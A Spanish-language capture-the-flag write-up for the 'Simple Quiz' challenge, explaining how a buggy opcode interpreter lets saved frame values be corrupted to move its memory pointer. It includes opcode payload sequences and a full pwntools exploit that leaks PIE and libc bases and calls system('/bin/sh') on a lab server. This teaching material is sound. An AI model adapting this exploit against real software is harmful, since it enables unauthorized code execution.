---
id: simple-quiz
sidebar_position: 3
title: "Simple Quiz"
tags: [intermedio, system-hacking, pwn, maquina-virtual, arbitrary-write, rop, pwntools]
---

# Simple Quiz

| Campo | Valor |
|-------|-------|
| **Categoría** | Hacking de Sistemas |
| **Dificultad** | 🟡 Intermedio |
| **Herramientas** | Ghidra (o IDA), pwntools, checksec |
| **Concepto clave** | Escapar de una máquina virtual de opcodes corrompiendo su puntero de ejecución para leer/escribir memoria arbitraria |

## Enunciado

El binario implementa un "quiz": una pequeña **máquina virtual (VM)** que ejecuta *opcodes* que
tú envías. El objetivo aparente es adivinar un número; el objetivo real es **abusar de la VM** para
tomar control del proceso y obtener una shell.

**Infraestructura del ejercicio:**
- Servidor del reto: `192.168.200.100`, puerto `5000`

---

## Teoría

### Qué es un reto de "VM pwn"

Algunos binarios implementan su propio **intérprete**: un bucle que lee instrucciones (opcodes) de
un "programa" y las ejecuta sobre una memoria interna. Es una CPU en miniatura escrita en C, con:

- un **arreglo de memoria** (la "pila" de la VM, aquí índices `0,1,2,…`),
- un **contador de programa** (`pc`): qué opcode toca ejecutar,
- un conjunto de **opcodes** (sumar, restar, saltar, imprimir, mover valores…).

El reto de seguridad es clásico: **si el intérprete no valida bien los índices o los saltos, el
"programa" de la VM puede salirse de su memoria y tocar la del proceso real**. Eso convierte a la
VM en una primitiva de *lectura/escritura arbitraria*.

### La VM de este reto

Analizando el binario (p. ej. con Ghidra), `FUN_0010134c` inicializa un **objeto VM** y
`FUN_00101470` define los opcodes. Cada opcode es una letra:

| Opcode | Letra | Qué hace |
|---|---|---|
| dup | `p` | duplica un valor de la memoria |
| add/sub/mul/div | `a`/`s`/`m`/`d` | operación aritmética entre índices o con un valor del usuario (`c`) |
| xor/shiftr/shiftl | `x`/`r`/`l` | operaciones de bits |
| jmp | `j` + sub-modo | saltos: `m` (incondicional), `z`/`n`/`g`/`l` (condicionales), y **`c`** (el peligroso) |
| print | `w` | imprime el valor de un índice → **permite fugas (leaks)** |
| submit | `c` | llama a la función `solve` de la VM |
| pop / exit | `e` | quita un valor / termina |
| **mov value** | `v` | **mueve el valor del índice 1 al índice 2** |
| **leave** | `b` | restaura `pc` y `mem_pc` desde la memoria |

El objetivo "oficial" del juego es producir un valor igual al que guarda `DAT_00105990` y llamar a
la función de `DAT_00105998`. Pero las piezas interesantes son otras tres: `jc`, `v` y `b`.

### La vulnerabilidad: corromper `sfp`/`ret` y `mem_pc`

El opcode `jc` **guarda en la memoria de la VM los valores internos `sfp` y `ret`** (el marco de
pila y la dirección de retorno del intérprete) y mueve el `pc`. Hasta aquí es un mecanismo legítimo
de "llamada" dentro de la VM.

El problema es que esos valores guardados **quedan al alcance de los demás opcodes**:

1. `jc` guarda `sfp` y `ret` en la memoria accesible de la VM.
2. Con `v` (mover valor) y la aritmética (`ac`, sumar un valor del usuario) se **modifican** esos
   `sfp`/`ret` guardados.
3. `b` (*leave*) **restaura** `pc` y `mem_pc` a partir de esos valores ya corrompidos.

El resultado: **`mem_pc` (el puntero a la memoria/opcodes de la VM) pasa a apuntar a donde el
atacante quiera**. Y como el objeto VM está en memoria junto a punteros reales del binario,
desplazar `mem_pc` permite **leer y escribir memoria arbitraria del proceso**.

### Las protecciones

```
Arch:    amd64-64-little
RELRO:   Full RELRO      → no se puede sobrescribir la GOT
Stack:   No canary found
NX:      NX enabled      → no se ejecuta código en pila/heap
PIE:     PIE enabled     → las direcciones del binario están aleatorizadas
```

Con **NX** y **Full RELRO**, las vías fáciles (shellcode en pila, overwrite de GOT) están cerradas.
Con **PIE**, ni siquiera sabemos dónde está el binario. Por eso el ataque **empieza por fugas de
información**: usar la escritura/lectura arbitraria para *leer* direcciones y derrotar PIE y ASLR,
y solo al final redirigir la ejecución a `system("/bin/sh")`.

---

## Solución

### El plan en cuatro pasos

La primitiva (mover `mem_pc` a voluntad) se usa en escalera, cada fuga habilita la siguiente:

1. **Fuga del binario (derrotar PIE):** apuntar `mem_pc` a un puntero a función dentro del objeto
   VM e imprimirlo (`w`) → se obtiene la **base del binario**.
2. **Fuga de libc (derrotar ASLR):** con la base conocida, reescribir el puntero de memoria de la
   VM para que apunte a `stdout` en la `.bss`, e imprimirlo → se obtiene una dirección de **libc**.
3. **Apuntar a `system`:** con la base de libc, reescribir el puntero a función del objeto VM para
   que valga la dirección de **`system`**.
4. **Disparar la shell:** colocar la dirección de la cadena `"/bin/sh"` en la memoria de la VM y
   ejecutar el opcode `c` (submit) → se ejecuta **`system("/bin/sh")`**.

### La secuencia que corrompe `mem_pc`

El patrón base (ilustrado en el writeup) es:

```
jc\x05            ; guarda sfp y ret en memoria, mueve el pc
ac\x04 + valor    ; suma un valor del usuario sobre el sfp/ret guardado
v\x05\x04         ; mueve el valor corrompido a la posición que lee 'leave'
b                 ; 'leave' restaura mem_pc desde el valor corrompido
```

Tras esa secuencia, `mem_pc` queda desplazado al offset elegido: la base para leer o escribir donde
haga falta.

### Script de solución (exploit completo)

```python
# pip install pwntools
from pwn import *

# p = process("./simple_quiz")
p = remote("192.168.200.100", 5000)

p.recvuntil("number !\n")

# --- Paso 1: fuga del binario (PIE) ---
payload  = b""
payload += b"jc\x05"
payload += b"c"
payload += b"q"
payload += b"ac\x04" + p64(0x12400000000)
payload += b"v\x05\x04"
payload += b"b"
p.sendafter("game !\n", payload)

p.recvuntil("[0x")
pie = int(p.recv(12), 16) - 0x12ec + 0x5020
log.info(hex(pie))

# --- Paso 2: fuga de libc vía stdout en la .bss ---
payload  = b""
payload += b"jc\x64"
payload += b"ac\x07" + p64(pie)
payload += b"e" * 0x44
payload += b"p\x00c"
payload += b"jc\x73"
payload += b"ac\x07" + p64(pie + 0x40)
payload += b"q"
payload += b"ac\x04" + p64(0x11f00000000)
payload += b"v\x05\x04"
payload += b"b"
payload += b"ac\xe0" + p64(0x4b00000000)
payload += b"v\xe1\xe0"
payload += b"b"
p.sendafter("bye !\n", payload)

p.recvuntil("[0x")
libc = int(p.recv(12), 16) - 0x1f7780
log.info(hex(libc))

# --- Pasos 3 y 4: apuntar a system y ejecutar system("/bin/sh") ---
payload  = b""
payload += b"jc\x1b"
payload += b"ac\x07" + p64(libc + 0x4ebf0)   # system
payload += b"ac\x07" + p64(libc + 0x1b51d2)  # "/bin/sh"
payload += b"c"
payload += b"q"
payload += b"ac\x04" + p64(0x12300000000)
payload += b"v\x05\x04"
payload += b"b"
p.sendafter("bye !\n", payload)

p.interactive()   # shell: cat flag
```

:::caution[Los offsets dependen de la libc]
Los desplazamientos `0x4ebf0` (system), `0x1b51d2` (`/bin/sh`) y `0x1f7780` (ajuste de `stdout`)
corresponden a la libc del servidor del reto. Si practicas en local con otra libc, recalcúlalos
(`readelf`, `one_gadget`, o la base filtrada menos el offset del símbolo).
:::

### Resultado

Con `p.interactive()` obtienes shell en el servidor; lee la flag (`ls`, `cat flag`).

:::info[Flag dinámica]
Este reto tiene **flag dinámica**: cambia en cada instancia.
:::

---

## ¿Qué aprendimos?

- **Un intérprete mal validado es una primitiva de lectura/escritura arbitraria.** Si los opcodes
  pueden tocar los metadatos de la propia VM (`pc`, `mem_pc`, `sfp`/`ret`), el "programa" escapa de
  su memoria y controla el proceso.
- **Las fugas van antes que el control de flujo.** Con PIE y ASLR, primero se *leen* direcciones
  (binario, luego libc) y solo al final se redirige la ejecución.
- **NX y Full RELRO no bastan.** Cierran shellcode-en-pila y overwrite de GOT, pero no impiden
  redirigir un puntero a función hacia `system` con las direcciones ya filtradas.
- **El objetivo final típico es `system("/bin/sh")`:** colocar el puntero a `/bin/sh` y saltar a
  `system` es el desenlace de la mayoría de los pwn de este estilo.
